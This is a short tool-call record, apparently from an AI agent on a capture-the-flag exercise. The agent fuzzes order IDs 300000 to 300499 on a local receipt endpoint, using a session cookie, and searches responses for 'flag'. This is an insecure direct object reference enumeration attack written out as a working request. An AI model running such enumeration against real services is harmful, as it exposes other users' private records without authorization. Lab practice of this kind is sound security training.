# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":10,"exclude-code":"404","fuzztag":true,"keyword":"flag","max-requests":500,"packet":"GET /order/{{int(300000-300499)}}/receipt HTTP/1.1\r\nHost: 127.0.0.1:32769\r\nCookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.aw0dyw.dbxb_TJc2romI6CC-2oD_j16S0g\r\n\r\n"},"identifier":"fuzz_order_ids_b500"}
```

